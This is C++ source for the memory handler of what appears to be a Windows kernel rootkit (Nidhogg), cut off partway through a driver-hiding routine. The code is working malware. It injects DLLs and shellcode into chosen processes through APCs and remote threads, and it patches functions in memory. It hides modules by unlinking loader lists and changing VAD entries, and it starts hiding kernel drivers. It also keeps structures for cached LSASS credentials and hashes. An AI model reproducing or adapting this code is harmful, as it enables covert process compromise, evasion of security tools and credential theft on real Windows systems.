#include "pch.h"
#include "MemoryHandler.h"

_IRQL_requires_max_(APC_LEVEL)
MemoryHandler::MemoryHandler() {
	lsassMetadata.Collected = false;
	lsassMetadata.DesKey = NULL;
	lsassMetadata.IvAddress = NULL;
	lsassMetadata.LogonSessionList = NULL;
	lsassMetadata.Lock.Init();
	cachedLsassInfo.Count = 0;
	cachedLsassInfo.AllocationSize = nullptr;
	cachedLsassInfo.Creds = NULL;
	cachedLsassInfo.DesKey.Data = NULL;
	cachedLsassInfo.Lock.Init();

	if (!InitializeList(&hiddenDrivers) || !InitializeList(&hiddenModules))
		ExRaiseStatus(STATUS_INSUFFICIENT_RESOURCES);
}

_IRQL_requires_same_
_IRQL_requires_(PASSIVE_LEVEL)
MemoryHandler::~MemoryHandler() {
	auto driverCleaner = [](_In_ HiddenDriverEntry* item) -> void {
		NidhoggMemoryHandler->UnhideDriver(item->DriverPath);
	};

	auto moduleCleaner = [](_In_ HiddenModuleEntry* item) -> void {
		NidhoggMemoryHandler->RestoreModule(item);
	};
	ClearList<HiddenItemsList, HiddenDriverEntry>(&hiddenDrivers, driverCleaner);
	FreeVirtualMemory(this->hiddenDrivers.Items);
	ClearList<HiddenItemsList, HiddenModuleEntry>(&hiddenModules, moduleCleaner);
	FreeVirtualMemory(this->hiddenModules.Items);

	AutoLock lsassLock(cachedLsassInfo.Lock);
	FreeVirtualMemory(cachedLsassInfo.AllocationSize);
	FreeVirtualMemory(cachedLsassInfo.DesKey.Data);
	FreeVirtualMemory(cachedLsassInfo.Iv.Data);

	if (cachedLsassInfo.Creds) {
		if (cachedLsassInfo.Count != 0) {
			for (ULONG i = 0; i < cachedLsassInfo.Count; i++) {
				if (cachedLsassInfo.Creds[i].Username.Length > 0) {
					RtlFreeUnicodeString(&cachedLsassInfo.Creds[i].Username);
					RtlFreeUnicodeString(&cachedLsassInfo.Creds[i].Domain);
					RtlFreeUnicodeString(&cachedLsassInfo.Creds[i].EncryptedHash);
				}
			}
			cachedLsassInfo.Count = 0;
		}
		FreeVirtualMemory(cachedLsassInfo.Creds);
	}

	if (lsassMetadata.Collected) {
		AutoLock lsassMetaLock(this->lsassMetadata.Lock);
		FreeVirtualMemory(lsassMetadata.DesKey);
		this->lsassMetadata.Collected = false;
	}
}

/*
* Description:
* InjectDllAPC is responsible to inject a dll in a certain usermode process with APC.
*
* Parameters:
* @dllInfo [_In_ IoctlDllInfo&] -- All the information regarding the injected dll.
*
* Returns:
* @status  [NTSTATUS]			  -- Whether successfuly injected or not.
*/
_IRQL_requires_(PASSIVE_LEVEL)
NTSTATUS MemoryHandler::InjectDllAPC(_In_ IoctlDllInfo& dllInfo) {
	PVOID dllPathAddress = nullptr;
	IoctlShellcodeInfo shellcodeInfo{};
	NTSTATUS status = STATUS_SUCCESS;
	WCHAR* mainDriveLetter = nullptr;
	PVOID loadLibraryAddress = nullptr;
	SIZE_T dllPathSize = strlen(dllInfo.DllPath) + 1;
	const WCHAR kernel32[] = L"\\Windows\\System32\\kernel32.dll";
	const SIZE_T fullPathLength = DRIVE_LETTER_SIZE + wcslen(kernel32) + 1;
	MemoryAllocator<WCHAR*> fullPath(fullPathLength * sizeof(WCHAR));

	if (!fullPath.IsValid())
		return STATUS_INSUFFICIENT_RESOURCES;

	__try {
		mainDriveLetter = GetMainDriveLetter();
		errno_t err = wcscpy_s(fullPath.Get(), fullPathLength, mainDriveLetter);

		if (err != 0)
			ExRaiseStatus(STATUS_INVALID_PARAMETER);
		err = wcscat_s(fullPath.Get(), fullPathLength, kernel32);

		if (err != 0)
			ExRaiseStatus(STATUS_INVALID_PARAMETER);
		loadLibraryAddress = GetUserModeFuncAddress("LoadLibraryA", fullPath.Get(), dllInfo.Pid);
	}
	__except (EXCEPTION_EXECUTE_HANDLER) {
		FreeVirtualMemory(mainDriveLetter);
		return GetExceptionCode();
	}
	FreeVirtualMemory(mainDriveLetter);

	// Creating the shellcode information for APC injection.
	status = ZwAllocateVirtualMemory(ZwCurrentProcess(), &dllPathAddress, 0, &dllPathSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

	if (!NT_SUCCESS(status) || !dllPathAddress) {
		if (NT_SUCCESS(status))
			status = STATUS_INSUFFICIENT_RESOURCES;
		return status;
	}
	memset(dllPathAddress, 0, dllPathSize);

	dllPathSize = strlen(dllInfo.DllPath) + 1;
	status = WriteProcessMemory(&(dllInfo.DllPath), PsGetCurrentProcess(), dllPathAddress, dllPathSize, KernelMode);

	if (!NT_SUCCESS(status)) {
		ZwFreeVirtualMemory(ZwCurrentProcess(), &dllPathAddress, &dllPathSize, MEM_DECOMMIT);
		return status;
	}

	shellcodeInfo.Parameter1 = dllPathAddress;
	shellcodeInfo.Parameter1Size = dllPathSize;
	shellcodeInfo.Parameter2 = NULL;
	shellcodeInfo.Parameter3 = NULL;
	shellcodeInfo.Pid = dllInfo.Pid;
	shellcodeInfo.Shellcode = loadLibraryAddress;
	shellcodeInfo.ShellcodeSize = sizeof(PVOID);

	status = InjectShellcodeAPC(shellcodeInfo, true);
	ZwFreeVirtualMemory(ZwCurrentProcess(), &dllPathAddress, &dllPathSize, MEM_DECOMMIT);
	return status;
}

/*
* Description:
* InjectDllThread is responsible to inject a dll in a certain usermode process with NtCreateThreadEx.
*
* Parameters:
* @dllInfo [_In_ IoctlDllInfo&] -- All the information regarding the injected dll.
*
* Returns:
* @status  [NTSTATUS]			  -- Whether successfuly injected or not.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS MemoryHandler::InjectDllThread(_In_ IoctlDllInfo& dllInfo) const {
	OBJECT_ATTRIBUTES objAttr{};
	CLIENT_ID cid = { 0 };
	HANDLE hProcess = NULL;
	HANDLE hTargetThread = NULL;
	PEPROCESS targetProcess = NULL;
	PVOID remoteAddress = NULL;
	PVOID loadLibraryAddress = nullptr;
	WCHAR* mainDriveLetter = nullptr;
	HANDLE pid = UlongToHandle(dllInfo.Pid);
	SIZE_T pathLength = strlen(dllInfo.DllPath) + 1;
	NTSTATUS status = PsLookupProcessByProcessId(pid, &targetProcess);

	if (!NT_SUCCESS(status))
		return status;
	const WCHAR kernel32[] = L"\\Windows\\System32\\kernel32.dll";
	const SIZE_T fullPathLength = DRIVE_LETTER_SIZE + wcslen(kernel32) + 1;
	MemoryAllocator<WCHAR*> fullPath(fullPathLength * sizeof(WCHAR));

	if (!fullPath.IsValid())
		return STATUS_INSUFFICIENT_RESOURCES;

	IrqlGuard irqlGuard(PASSIVE_LEVEL);
	__try {
		mainDriveLetter = GetMainDriveLetter();
		errno_t err = wcscpy_s(fullPath.Get(), fullPathLength, mainDriveLetter);

		if (err != 0)
			ExRaiseStatus(STATUS_INVALID_PARAMETER);
		err = wcscat_s(fullPath.Get(), fullPathLength, kernel32);

		if (err != 0)
			ExRaiseStatus(STATUS_INVALID_PARAMETER);
		loadLibraryAddress = GetUserModeFuncAddress("LoadLibraryA", fullPath.Get(), dllInfo.Pid);
	}
	__except (EXCEPTION_EXECUTE_HANDLER) {
		FreeVirtualMemory(mainDriveLetter);
		return GetExceptionCode();
	}
	FreeVirtualMemory(mainDriveLetter);
	irqlGuard.UnsetIrql();

	InitializeObjectAttributes(&objAttr, NULL, OBJ_KERNEL_HANDLE, NULL, NULL);
	cid.UniqueProcess = pid;
	cid.UniqueThread = NULL;

	status = ZwOpenProcess(&hProcess, PROCESS_ALL_ACCESS, &objAttr, &cid);

	if (!NT_SUCCESS(status)) {
		ObDereferenceObject(targetProcess);
		return status;
	}

	status = ZwAllocateVirtualMemory(hProcess, &remoteAddress, 0, &pathLength, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READ);

	if (!NT_SUCCESS(status)) {
		ZwClose(hProcess);
		ObDereferenceObject(targetProcess);
		return status;
	}

	pathLength = strlen(dllInfo.DllPath) + 1;

	status = WriteProcessMemory(&(dllInfo.DllPath), targetProcess, remoteAddress, pathLength, KernelMode);

	if (!NT_SUCCESS(status)) {
		ZwFreeVirtualMemory(hProcess, &remoteAddress, &pathLength, MEM_DECOMMIT);
		ZwClose(hProcess);
		ObDereferenceObject(targetProcess);
		return status;
	}

	// Making sure that for the creation the thread has access to kernel addresses and restoring the permissions right after.
	status = RtlCreateUserThread(
		hProcess,
		NULL,
		FALSE,
		0,
		0,
		0,
		reinterpret_cast<PUSER_THREAD_START_ROUTINE>(loadLibraryAddress),
		remoteAddress,
		&hTargetThread,
		&cid
	);

	if (hTargetThread)
		ZwClose(hTargetThread);

	if (!NT_SUCCESS(status))
		ZwFreeVirtualMemory(hProcess, &remoteAddress, &pathLength, MEM_DECOMMIT);

	ZwClose(hProcess);
	ObDereferenceObject(targetProcess);
	return status;
}

/*
* Description:
* InjectShellcodeAPC is responsible to inject a shellcode in a certain usermode process.
*
* Parameters:
* @ShellcodeInfo [_In_ IoctlShellcodeInfo&] -- All the information regarding the injected shellcode.
* @isInjectedDll [_In_ bool]				  -- Whether the shellcode is injected from InjectDllAPC or not.
*
* Returns:
* @status		 [NTSTATUS]					  -- Whether successfuly injected or not.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS MemoryHandler::InjectShellcodeAPC(_In_ IoctlShellcodeInfo& shellcodeInformation, _In_ bool isInjectedDll) {
	OBJECT_ATTRIBUTES objAttr{};
	CLIENT_ID cid = { 0 };
	HANDLE hProcess = NULL;
	PEPROCESS targetProcess = NULL;
	PETHREAD targetThread = NULL;
	PKAPC shellcodeApc = NULL;
	PKAPC prepareApc = NULL;
	bool shellcodeQueued = false;
	bool prepareQueued = false;
	PVOID remoteParameters[3]{};
	PVOID remoteAddress = NULL;
	NTSTATUS status = STATUS_SUCCESS;
	PVOID remoteData = NULL;
	SIZE_T dataSize = isInjectedDll ? shellcodeInformation.Parameter1Size : shellcodeInformation.ShellcodeSize;

	if (!shellcodeInformation.Shellcode || dataSize == 0)
		return STATUS_INVALID_PARAMETER;
	HANDLE pid = UlongToHandle(shellcodeInformation.Pid);
	status = PsLookupProcessByProcessId(pid, &targetProcess);

	if (!NT_SUCCESS(status))
		return status;

	// Find APC suitable thread.
	__try {
		targetThread = FindAlertableThread(pid);
	}
	__except (EXCEPTION_EXECUTE_HANDLER) {
		ObDereferenceObject(targetProcess);
		return GetExceptionCode();
	}

	do {
		if (!NT_SUCCESS(status) || !targetThread) {
			if (NT_SUCCESS(status))
				status = STATUS_NOT_FOUND;
			break;
		}

		// Allocate and write the shellcode.
		InitializeObjectAttributes(&objAttr, NULL, OBJ_KERNEL_HANDLE, NULL, NULL);
		cid.UniqueProcess = pid;
		cid.UniqueThread = NULL;

		status = ZwOpenProcess(&hProcess, PROCESS_ALL_ACCESS, &objAttr, &cid);

		if (!NT_SUCCESS(status))
			break;

		status = ZwAllocateVirtualMemory(hProcess, &remoteAddress, 0, &dataSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READ);

		if (!NT_SUCCESS(status))
			break;

		dataSize = isInjectedDll ? shellcodeInformation.Parameter1Size : shellcodeInformation.ShellcodeSize;
		remoteData = isInjectedDll ? shellcodeInformation.Parameter1 : shellcodeInformation.Shellcode;
		status = WriteProcessMemory(remoteData, targetProcess, remoteAddress, dataSize,
			isInjectedDll ? UserMode : KernelMode);

		if (!NT_SUCCESS(status))
			break;
		if (!isInjectedDll) {
			PVOID parameters[] = { shellcodeInformation.Parameter1, shellcodeInformation.Parameter2,
				shellcodeInformation.Parameter3 };
			SIZE_T parameterSizes[] = { shellcodeInformation.Parameter1Size,
				shellcodeInformation.Parameter2Size, shellcodeInformation.Parameter3Size };
			for (SIZE_T i = 0; i < RTL_NUMBER_OF(parameters); ++i) {
				if (!parameterSizes[i]) continue;
				if (!parameters[i]) { status = STATUS_INVALID_PARAMETER; break; }
				SIZE_T allocationSize = parameterSizes[i];
				status = ZwAllocateVirtualMemory(hProcess, &remoteParameters[i], 0,
					&allocationSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
				if (!NT_SUCCESS(status)) break;
				status = WriteProcessMemory(parameters[i], targetProcess, remoteParameters[i],
					parameterSizes[i], KernelMode);
				if (!NT_SUCCESS(status)) break;
			}
			if (!NT_SUCCESS(status)) break;
		}

		// Create and execute the APCs.
		shellcodeApc = AllocateMemory<PKAPC>(sizeof(KAPC), false);
		prepareApc = AllocateMemory<PKAPC>(sizeof(KAPC), false);

		if (!shellcodeApc || !prepareApc) {
			status = STATUS_INSUFFICIENT_RESOURCES;
			break;
		}
		KeInitializeApc(prepareApc, targetThread, OriginalApcEnvironment, static_cast<PKKERNEL_ROUTINE>(&PrepareApcCallback), NULL, NULL, KernelMode, NULL);

		if (isInjectedDll)
			KeInitializeApc(shellcodeApc, targetThread, OriginalApcEnvironment, static_cast<PKKERNEL_ROUTINE>(&ApcInjectionCallback), 
				NULL, static_cast<PKNORMAL_ROUTINE>(shellcodeInformation.Shellcode), UserMode, remoteAddress);
		else
			KeInitializeApc(shellcodeApc, targetThread, OriginalApcEnvironment, static_cast<PKKERNEL_ROUTINE>(&ApcInjectionCallback), 
				NULL, static_cast<PKNORMAL_ROUTINE>(remoteAddress), UserMode, remoteParameters[0]);

		if (!KeInsertQueueApc(shellcodeApc, remoteParameters[1], remoteParameters[2], FALSE)) {
			status = STATUS_UNSUCCESSFUL;
			break;
		}
		shellcodeQueued = true;

		if (!KeInsertQueueApc(prepareApc, NULL, NULL, FALSE)) {
			status = STATUS_UNSUCCESSFUL;
			break;
		}
		prepareQueued = true;

		if (PsIsThreadTerminating(targetThread))
			status = STATUS_THREAD_IS_TERMINATING;

	} while (false);


	if (!NT_SUCCESS(status)) {
		if (remoteAddress && !shellcodeQueued && hProcess) {
			SIZE_T allocationSize = 0;
			ZwFreeVirtualMemory(hProcess, &remoteAddress, &allocationSize, MEM_RELEASE);
		}
		if (!shellcodeQueued && hProcess) {
			for (SIZE_T i = 0; i < RTL_NUMBER_OF(remoteParameters); ++i) {
				if (remoteParameters[i]) {
					SIZE_T allocationSize = 0;
					ZwFreeVirtualMemory(hProcess, &remoteParameters[i], &allocationSize, MEM_RELEASE);
				}
			}
		}
		if (!prepareQueued)
			FreeVirtualMemory(prepareApc);
		if (!shellcodeQueued)
			FreeVirtualMemory(shellcodeApc);
	}

	if (targetThread)
		ObDereferenceObject(targetThread);

	if (targetProcess)
		ObDereferenceObject(targetProcess);

	if (hProcess)
		ZwClose(hProcess);

	return status;
}

/*
* Description:
* InjectShellcodeThread is responsible to inject a shellcode in a certain usermode process with NtCreateThreadEx.
*
* Parameters:
* @ShellcodeInfo [_In_ IoctlShellcodeInfo&] -- All the information regarding the injected shellcode.
*
* Returns:
* @status		 [NTSTATUS]					  -- Whether successfuly injected or not.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS MemoryHandler::InjectShellcodeThread(_In_ IoctlShellcodeInfo& shellcodeInfo) const {
	OBJECT_ATTRIBUTES objAttr{};
	CLIENT_ID cid = { 0 };
	HANDLE hProcess = NULL;
	HANDLE hTargetThread = NULL;
	PEPROCESS targetProcess = NULL;
	PVOID remoteAddress = NULL;
	SIZE_T shellcodeSize = shellcodeInfo.ShellcodeSize;
	HANDLE pid = UlongToHandle(shellcodeInfo.Pid);
	NTSTATUS status = PsLookupProcessByProcessId(pid, &targetProcess);

	if (!NT_SUCCESS(status))
		return status;

	InitializeObjectAttributes(&objAttr, NULL, OBJ_KERNEL_HANDLE, NULL, NULL);
	cid.UniqueProcess = pid;
	cid.UniqueThread = NULL;
	status = ZwOpenProcess(&hProcess, PROCESS_ALL_ACCESS, &objAttr, &cid);
	
	do {
		if (!NT_SUCCESS(status))
			break;
		status = ZwAllocateVirtualMemory(hProcess, &remoteAddress, 0, &shellcodeSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READ);

		if (!NT_SUCCESS(status))
			break;
		shellcodeSize = shellcodeInfo.ShellcodeSize;
		status = WriteProcessMemory(shellcodeInfo.Shellcode, targetProcess, remoteAddress, shellcodeSize, KernelMode);

		if (!NT_SUCCESS(status))
			break;

		// Making sure that for the creation the thread has access to kernel addresses and restoring the permissions right after.
		status = RtlCreateUserThread(
			hProcess,
			NULL,
			FALSE,
			0,
			0,
			0,
			reinterpret_cast<PUSER_THREAD_START_ROUTINE>(remoteAddress),
			remoteAddress,
			&hTargetThread,
			&cid
		);

	} while (false);

	if (hTargetThread)
		ZwClose(hTargetThread);

	if (!NT_SUCCESS(status) && remoteAddress)
		ZwFreeVirtualMemory(hProcess, &remoteAddress, &shellcodeSize, MEM_DECOMMIT);

	if (hProcess)
		ZwClose(hProcess);

	if (targetProcess)
		ObDereferenceObject(targetProcess);

	return status;
}

/*
* Description:
* PatchModule is responsible for patching a certain moudle in a certain process.
*
* Parameters:
* @ModuleInformation [_In_ IoctlPatchedModule&] -- All the information regarding the module that needs to be patched.
*
* Returns:
* @status			 [NTSTATUS]			   -- Whether successfuly patched or not.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS MemoryHandler::PatchModule(_In_ IoctlPatchedModule& moduleInformation) {
	PEPROCESS targetProcess = nullptr;
	PVOID functionAddress = NULL;
	
	NTSTATUS status = PsLookupProcessByProcessId(ULongToHandle(moduleInformation.Pid), &targetProcess);

	if (!NT_SUCCESS(status))
		return status;

	// Getting the PEB.
	__try {
		functionAddress = GetUserModeFuncAddress(moduleInformation.FunctionName, moduleInformation.ModuleName, moduleInformation.Pid);
	}
	__except (EXCEPTION_EXECUTE_HANDLER) {
		ObDereferenceObject(targetProcess);
		return GetExceptionCode();
	}
	status = WriteProcessMemory(moduleInformation.Patch, targetProcess, functionAddress, moduleInformation.PatchLength, KernelMode);
	ObDereferenceObject(targetProcess);
	return status;
}

/*
* Description:
* HideModule is responsible for hiding user mode module that is loaded in a process.
*
* Parameters:
* @moduleInformation [_In_ IoctlHiddenModuleInfo&] -- Required information, contains PID and module's name.
*
* Returns:
* @status			 [NTSTATUS]						 -- Whether successfuly hidden or not.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS MemoryHandler::HideModule(_In_ IoctlHiddenModuleInfo& moduleInformation) {
	PLDR_DATA_TABLE_ENTRY pebEntry = nullptr;
	KAPC_STATE state;
	NTSTATUS status = STATUS_SUCCESS;
	PEPROCESS targetProcess = NULL;
	LARGE_INTEGER time = { 0 };
	PVOID moduleBase = NULL;
	HiddenModuleEntry entry = { 0 };
	time.QuadPart = ONE_SECOND;

	if (!moduleInformation.ModuleName || moduleInformation.Pid == SYSTEM_PROCESS_PID)
		return STATUS_INVALID_PARAMETER;
	SIZE_T moduleNameLen = wcslen(moduleInformation.ModuleName);

	// Getting the process's PEB.
	status = PsLookupProcessByProcessId(ULongToHandle(moduleInformation.Pid), &targetProcess);

	if (!NT_SUCCESS(status))
		return status;

	entry.ModuleName = AllocateMemory<WCHAR*>((moduleNameLen + 1) * sizeof(WCHAR));

	if (!entry.ModuleName) {
		ObDereferenceObject(targetProcess);
		return STATUS_INSUFFICIENT_RESOURCES;
	}
	errno_t err = wcscpy_s(entry.ModuleName, moduleNameLen + 1, moduleInformation.ModuleName);

	if (err != 0) {
		FreeVirtualMemory(entry.ModuleName);
		ObDereferenceObject(targetProcess);
		return STATUS_INVALID_PARAMETER;
	}

	do {
		KeStackAttachProcess(targetProcess, &state);
		PREALPEB targetPeb = reinterpret_cast<PREALPEB>(PsGetProcessPeb(targetProcess));

		if (!targetPeb) {
			KeUnstackDetachProcess(&state);
			status = STATUS_ABANDONED;
			break;
		}

		for (UINT16 i = 0; !targetPeb->LoaderData && i < 10; i++) {
			KeDelayExecutionThread(KernelMode, FALSE, &time);
		}

		if (!targetPeb->LoaderData) {
			KeUnstackDetachProcess(&state);
			status = STATUS_ABANDONED_WAIT_0;
			break;
		}

		if (!&targetPeb->LoaderData->InLoadOrderModuleList) {
			KeUnstackDetachProcess(&state);
			status = STATUS_ABANDONED_WAIT_0;
			break;
		}

		// Finding the module inside the process.
		status = STATUS_NOT_FOUND;

		for (PLIST_ENTRY pListEntry = targetPeb->LoaderData->InLoadOrderModuleList.Flink;
			pListEntry != &targetPeb->LoaderData->InLoadOrderModuleList;
			pListEntry = pListEntry->Flink) {

			pebEntry = CONTAINING_RECORD(pListEntry, LDR_DATA_TABLE_ENTRY, InLoadOrderLinks);

			if (!pebEntry) {
				continue;
			}

			if (pebEntry->FullDllName.Length / sizeof(WCHAR) != moduleNameLen) {
				continue;
			}

			if (_wcsnicmp(pebEntry->FullDllName.Buffer, moduleInformation.ModuleName, moduleNameLen) == 0) {
				entry.OriginalEntry = pListEntry;
				entry.Pid = moduleInformation.Pid;
				entry.Links.InLoadOrderLinks = pebEntry->InLoadOrderLinks;
				entry.Links.InInitializationOrderLinks = pebEntry->InInitializationOrderLinks;
				entry.Links.InMemoryOrderLinks = pebEntry->InMemoryOrderLinks;
				entry.Links.HashLinks = pebEntry->HashLinks;
				moduleBase = pebEntry->DllBase;
				RemoveEntryList(&pebEntry->InLoadOrderLinks);
				RemoveEntryList(&pebEntry->InInitializationOrderLinks);
				RemoveEntryList(&pebEntry->InMemoryOrderLinks);
				RemoveEntryList(&pebEntry->HashLinks);
				status = STATUS_SUCCESS;
				break;
			}
		}
		KeUnstackDetachProcess(&state);
	} while (false);

	if (!NT_SUCCESS(status)) {
		FreeVirtualMemory(entry.ModuleName);
		ObDereferenceObject(targetProcess);
		return status;
	}
	status = VadHideObject(targetProcess, reinterpret_cast<ULONG_PTR>(moduleBase), entry);

	// Need to handle the case where the module is incorrectly hidden carefully to avoid BSOD.
	if (!NT_SUCCESS(status)) {
		if (!NT_SUCCESS(RestorePebModule(targetProcess, &entry)))
			status = STATUS_UNSUCCESSFUL;
		FreeVirtualMemory(entry.ModuleName);
		ObDereferenceObject(targetProcess);
		return status;
	}

	if (!AddHiddenModule(entry)) {
		ObDereferenceObject(targetProcess);
		status = RestoreModule(&entry);

		if (NT_SUCCESS(status))
			status = STATUS_INSUFFICIENT_RESOURCES;
		return status;
	}

	ObDereferenceObject(targetProcess);
	return status;
}

/*
* Description:
* RestoreModule is responsible for restoring a hidden user mode module that is loaded in a process.
* 
* Parameters:
* @moduleInformation [_In_ IoctlHiddenModuleInfo&] -- Required information, contains PID and module's name.
* 
* Returns:
* @status			 [NTSTATUS]						 -- Whether successfuly restored or not.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS MemoryHandler::RestoreModule(_In_ IoctlHiddenModuleInfo& moduleInformation) {
	HiddenModuleEntry* entry = nullptr;

	__try {
		entry = FindHiddenModule(moduleInformation);
	}
	__except (EXCEPTION_EXECUTE_HANDLER) {
		return GetExceptionCode();
	}
	return RestoreModule(entry);
}

_IRQL_requires_max_(APC_LEVEL)
void MemoryHandler::RestoreModules(_In_ ULONG pid) {
	auto finder = [](_In_ const HiddenModuleEntry* item, _In_ ULONG pid) {
		return item->Pid == pid;
	};
	HiddenModuleEntry* item = FindListEntry<HiddenItemsList, HiddenModuleEntry, ULONG>(hiddenModules, pid, finder);

	while (item) {
		if (!NT_SUCCESS(RestoreModule(item)))
			break;
		item = FindListEntry<HiddenItemsList, HiddenModuleEntry, ULONG>(hiddenModules, pid, finder);
	}
}

/*
* Description:
* RestoreModule is responsible for restoring a hidden user mode module that is loaded in a process.
* 
* Parameters:
* @moduleEntry [_In_ HiddenModuleEntry*] -- Required information, contains the module's entry.
* 
* Returns:
* @status	   [NTSTATUS]				 -- Whether successfuly restored or not.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS MemoryHandler::RestoreModule(_In_ HiddenModuleEntry* moduleEntry) {
	KAPC_STATE state = { 0 };
	NTSTATUS status = STATUS_SUCCESS;
	PEPROCESS targetProcess = NULL;
	LARGE_INTEGER time = { 0 };
	time.QuadPart = ONE_SECOND;

	if (!moduleEntry)
		return STATUS_INVALID_PARAMETER;
	auto finder = [](_In_ const HiddenModuleEntry* item, _In_ HiddenModuleEntry* searched) {
		return item == searched;
	};
	moduleEntry = ExtractListEntry<HiddenItemsList, HiddenModuleEntry, HiddenModuleEntry*>(
		&hiddenModules, moduleEntry, finder);
	if (!moduleEntry)
		return STATUS_NOT_FOUND;
	status = PsLookupProcessByProcessId(ULongToHandle(moduleEntry->Pid), &targetProcess);

	if (!NT_SUCCESS(status)) {
		AddEntry<HiddenItemsList, HiddenModuleEntry>(&hiddenModules, moduleEntry);
		return status;
	}
	if (!moduleEntry->PebRestored) {
		status = RestorePebModule(targetProcess, moduleEntry);
		if (!NT_SUCCESS(status)) {
			ObDereferenceObject(targetProcess);
			AddEntry<HiddenItemsList, HiddenModuleEntry>(&hiddenModules, moduleEntry);
			return status;
		}
		moduleEntry->PebRestored = true;
	}

	if (NT_SUCCESS(status)) {
		if (moduleEntry->VadNode->u.VadFlags.VadType == VadImageMap)
			status = moduleEntry->VadModuleName ?
				VadRestoreObject(targetProcess, moduleEntry->VadNode, moduleEntry->VadModuleName) : STATUS_SUCCESS;
		else
			status = VadRestoreObject(targetProcess, moduleEntry->VadNode, nullptr,
				moduleEntry->OriginalVadProtection);
	}
	ObDereferenceObject(targetProcess);
	if (!NT_SUCCESS(status)) {
		AddEntry<HiddenItemsList, HiddenModuleEntry>(&hiddenModules, moduleEntry);
		return status;
	}
	FreeVirtualMemory(moduleEntry->ModuleName);
	FreeVirtualMemory(moduleEntry->VadModuleName);

	FreeVirtualMemory(moduleEntry);
	return status;
}

/*
* Description:
* RestorePebModule is responsible for restoring a hidden user mode module that is loaded in a process.
* 
* Parameters:
* @process		[_In_ PEPROCESS&]		  -- Required information, contains the process's EPROCESS.
* @moduleEntry	[_In_ HiddenModuleEntry&] -- Required information, contains the module's entry.
* 
* Returns:
* @status		[NTSTATUS]				  -- Whether successfuly restored or not.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS MemoryHandler::RestorePebModule(_In_ PEPROCESS& process, _In_ HiddenModuleEntry* moduleEntry) {
	KAPC_STATE state = { 0 };
	PLDR_DATA_TABLE_ENTRY pebEntry = nullptr;
	LARGE_INTEGER time = { 0 };
	NTSTATUS status = STATUS_UNSUCCESSFUL;
	time.QuadPart = ONE_SECOND;

	constexpr auto RestoreSavedLinks = [](PLIST_ENTRY entry, const LIST_ENTRY& savedLinks) -> bool {
		__try {
			if (!entry || !savedLinks.Blink || !savedLinks.Flink ||
				savedLinks.Blink->Flink != savedLinks.Flink ||
				savedLinks.Flink->Blink != savedLinks.Blink) {
				return false;
			}

			entry->Blink = savedLinks.Blink;
			entry->Flink = savedLinks.Flink;
			savedLinks.Blink->Flink = entry;
			savedLinks.Flink->Blink = entry;
		}
		__except (EXCEPTION_EXECUTE_HANDLER) {
			return false;
		}
		return true;
	};

	if (!process || !moduleEntry)
		return STATUS_INVALID_PARAMETER;
	KeStackAttachProcess(process, &state);

	do {
		PREALPEB targetPeb = reinterpret_cast<PREALPEB>(PsGetProcessPeb(process));

		if (!targetPeb) {
			status = STATUS_ABANDONED;
			break;
		}

		for (UINT16 i = 0; !targetPeb->LoaderData && i < 10; i++) {
			KeDelayExecutionThread(KernelMode, FALSE, &time);
		}

		if (!targetPeb->LoaderData) {
			status = STATUS_ABANDONED_WAIT_0;
			break;
		}

		if (!&targetPeb->LoaderData->InLoadOrderModuleList) {
			status = STATUS_ABANDONED_WAIT_0;
			break;
		}

		if (!moduleEntry->OriginalEntry) {
			status = STATUS_INVALID_PARAMETER;
			break;
		}

		pebEntry = CONTAINING_RECORD(moduleEntry->OriginalEntry, LDR_DATA_TABLE_ENTRY, InLoadOrderLinks);

		if (!RestoreSavedLinks(&pebEntry->InLoadOrderLinks, moduleEntry->Links.InLoadOrderLinks))
			InsertTailList(&targetPeb->LoaderData->InLoadOrderModuleList, &pebEntry->InLoadOrderLinks);

		if (!RestoreSavedLinks(&pebEntry->InMemoryOrderLinks, moduleEntry->Links.InMemoryOrderLinks))
			InsertTailList(&targetPeb->LoaderData->InMemoryOrderModuleList, &pebEntry->InMemoryOrderLinks);

		if (!RestoreSavedLinks(&pebEntry->InInitializationOrderLinks, moduleEntry->Links.InInitializationOrderLinks))
			InsertTailList(&targetPeb->LoaderData->InInitializationOrderModuleList, &pebEntry->InInitializationOrderLinks);

		if (!RestoreSavedLinks(&pebEntry->HashLinks, moduleEntry->Links.HashLinks)) {
			InitializeListHead(&pebEntry->HashLinks);
		}

		status = STATUS_SUCCESS;
	} while (false);
	
	KeUnstackDetachProcess(&state);
	return status;
}

/*
* Description:
* HideDriver is responsible for hiding a kernel driver.
*
* Parameters:
* @driverPath [wchar_t*] -- Required information, contains the driver's information.
*
* Returns:
* @status	  [NTSTATUS] -- Whether successfuly hidden or not.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS MemoryHandler::HideDriver(_In_ wchar_t* driverPath) {
	HiddenDriverEntry hiddenDriver = { 0 };
	PKLDR_DATA_TABLE_ENTRY loadedModulesEntry = NULL;
	NTSTATUS status = STATUS_NOT_FOUND;

	if (!IsValidPath(driverPath))
		return STATUS_INVALID_PARAMETER;

	if (!ExAcquireResourceExclusiveLite(PsLoadedModuleResource, 1))
		return STATUS_ABANDONED;

	for (PLIST_ENTRY pListEntry = PsLoadedModuleList->InLoadOrderLinks.Flink;
		pListEntry != &PsLoadedModuleList->InLoadOrderLinks;
		pListEntry = pListEntry->Flink) {

		loadedModulesEntry = CONTAINING_RECORD(pListEntry, KLDR_DATA_TABLE_ENTRY, InLoadOrderLinks);

		if (_wcsnicmp(loadedModulesEntry->FullDllName.Buffer, driverPath,
			loadedModulesEntry->FullDllName.Length / sizeof(wchar_t) - 4) == 0) {
			SIZE_T driverPathLength = loadedModulesEntry->FullDllName.Length / sizeof(wchar_t);

			if (driverPathLength >= RTL_NUMBER_OF(hiddenDriver.DriverPath)) {
				status = STATUS_INVALID_PARAMETER;
				break;
			}
